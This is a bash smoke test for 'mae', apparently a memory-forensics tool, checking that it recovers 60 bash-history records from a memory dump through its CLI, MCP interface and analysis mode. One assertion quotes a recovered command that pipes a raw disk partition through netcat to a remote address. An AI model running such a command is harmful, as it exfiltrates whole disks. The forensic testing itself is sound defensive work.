#!/usr/bin/env bash
set -euo pipefail

project_dir="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
image_path="${1:-/home/rayserver/memory/victoria-v8.memdump.img}"
mae_binary="${MAE_BIN:-$project_dir/target/release/mae}"
reference="$project_dir/tests/corpus/expected-ulysses-linux-bash-history.json"

python3 - "$mae_binary" "$image_path" "$reference" <<'PY'
import collections
import hashlib
import json
import subprocess
import sys

binary, image, reference_path = sys.argv[1:]
reference = json.load(open(reference_path))
assert hashlib.sha256(open(image, "rb").read()).hexdigest() == reference["image_sha256"]
expected = collections.Counter(
    (row["pid"], row["process_name"], row["timestamp_unix_seconds"], row["command"])
    for row in reference["records"]
)

def invoke(args, data=None):
    return subprocess.run(args, input=data, text=True, capture_output=True, check=True)

cli = json.loads(invoke([
    binary, "linux-bash-history", image, "--pid", "2042", "--json",
]).stdout)
assert cli["status"] == "found" and cli["active_list_status"] == "complete", cli
assert cli["profile_source"].endswith("Debian5_26-mae-generated.zip"), cli
assert cli["total_entry_count"] == len(reference["records"]) == 60, cli
assert cli["processes_scanned"] == 1 and not cli["truncated"], cli
process = cli["processes"][0]
assert process["pid"] == 2042 and process["comm"] == "bash", process
assert process["active_list_member"] is True and process["status"] == "complete", process
assert process["unreadable_pages"] == 0 and process["heap_range"][1] > process["heap_range"][0], process
actual = collections.Counter(
    (entry["pid"], entry["process_name"], entry["timestamp_unix_seconds"], entry["command"])
    for entry in process["entries"]
)
assert actual == expected, {"missing": list((expected - actual).items()), "extra": list((actual - expected).items())}

limited = json.loads(invoke([
    binary, "linux-bash-history", image, "--pid", "2042", "--max-results", "5", "--json",
]).stdout)
assert limited["status"] == "incomplete" and limited["truncated"], limited
assert limited["total_entry_count"] == 60 and len(limited["processes"][0]["entries"]) == 5, limited

mcp = invoke([binary, "mcp"], json.dumps({
    "jsonrpc": "2.0", "id": 1, "method": "tools/call",
    "params": {"name": "mae_linux_bash_history", "arguments": {"path": image, "pid": 2042}},
}) + "\n")
mcp_report = json.loads(mcp.stdout.splitlines()[0])["result"]["structuredContent"]
assert mcp_report["status"] == "found" and mcp_report["total_entry_count"] == 60, mcp_report
mcp_actual = collections.Counter(
    (entry["pid"], entry["process_name"], entry["timestamp_unix_seconds"], entry["command"])
    for process in mcp_report["processes"] for entry in process["entries"]
)
assert mcp_actual == expected

analysis = json.loads(invoke([binary, "analyze", image, "--json"]).stdout)
summary = next(item for item in analysis["artifact_summaries"] if item["extractor"] == "linux_bash_history")
assert summary["status"] == "found" and summary["count"] == 60, summary
assert any("dd if=/dev/sda1 | nc 192.168.56.1 8888" in example for example in summary["examples"]), summary
print("Linux Bash history smoke passed: all 60 Volatility 2.6.1 rows match through CLI, result limit, general analysis, and Codex MCP")
PY
